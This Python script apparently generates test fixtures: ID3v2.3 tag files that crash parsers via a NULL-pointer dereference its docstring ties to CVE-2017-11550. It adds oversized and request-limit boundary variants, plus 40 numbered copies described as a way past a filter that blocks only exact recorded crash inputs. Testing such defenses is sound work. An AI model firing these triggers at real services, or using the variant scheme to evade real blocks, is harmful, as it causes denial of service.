"""Write ID3v2.3 test tags: good.id3 (valid), poison.id3 (CVE-2017-11550 trigger),
big_poison.id3 (the same trigger behind a 6,000-byte title, larger than a 2 KB
receive buffer), max_poison.id3 (the trigger in a request of 65,535 bytes, just
under the service's 65,536-byte request limit) and over_poison.id3 (one byte
over that limit, which the service must refuse).

The poison tag has a TYER frame whose text-encoding byte is 0x05, which no encoding
uses. id3_parse_string() returns NULL and id3_compat_fixup() hands it to
id3_ucs4_length(), which dereferences it.

poison-NN.id3 and big_poison-NN.id3 (NN = 00..19) carry the same trigger behind a
numbered title, so each is a different request: the door refuses only the exact
bytes of a recorded case, so a trial that needs one crash per iteration sends a
fresh variant each time.
"""

import struct
import sys


def frame(fid: bytes, data: bytes) -> bytes:
    return fid + struct.pack(">I", len(data)) + b"\x00\x00" + data


def tag(frames: bytes) -> bytes:
    size = len(frames)
    syncsafe = bytes([(size >> 21) & 0x7F, (size >> 14) & 0x7F, (size >> 7) & 0x7F, size & 0x7F])
    return b"ID3\x03\x00\x00" + syncsafe + frames


def sized_poison(total: int) -> bytes:
    """The trigger in a tag of exactly `total` bytes: the title carries the rest."""
    head = 10 + 11 + 10 + 1 + len(b"2017")  # tag, TIT2, TYER header, encoding, year
    return tag(frame(b"TIT2", b"\x00" + b"N" * (total - head)) + frame(b"TYER", b"\x052017"))


out = sys.argv[1] if len(sys.argv) > 1 else "."
tags = {
    "good.id3": tag(frame(b"TIT2", b"\x00Night Drive") + frame(b"TYER", b"\x002017")),
    "poison.id3": tag(frame(b"TIT2", b"\x00Night Drive") + frame(b"TYER", b"\x052017")),
    "big_poison.id3": tag(frame(b"TIT2", b"\x00" + b"N" * 6000) + frame(b"TYER", b"\x052017")),
    "max_poison.id3": sized_poison(65535),
    "over_poison.id3": sized_poison(65537),
}
for i in range(20):
    title = b"Night Drive %02d" % i
    tags[f"poison-{i:02d}.id3"] = tag(frame(b"TIT2", b"\x00" + title) + frame(b"TYER", b"\x052017"))
    tags[f"big_poison-{i:02d}.id3"] = tag(frame(b"TIT2", b"\x00" + title + b"N" * 6000) + frame(b"TYER", b"\x052017"))
for name, data in tags.items():
    with open(f"{out}/{name}", "wb") as f:
        f.write(data)
print(
    f"good.id3 {len(tags['good.id3'])} bytes, poison.id3 {len(tags['poison.id3'])} bytes, "
    f"big_poison.id3 {len(tags['big_poison.id3'])} bytes, 20 poison and 20 big_poison variants"
)
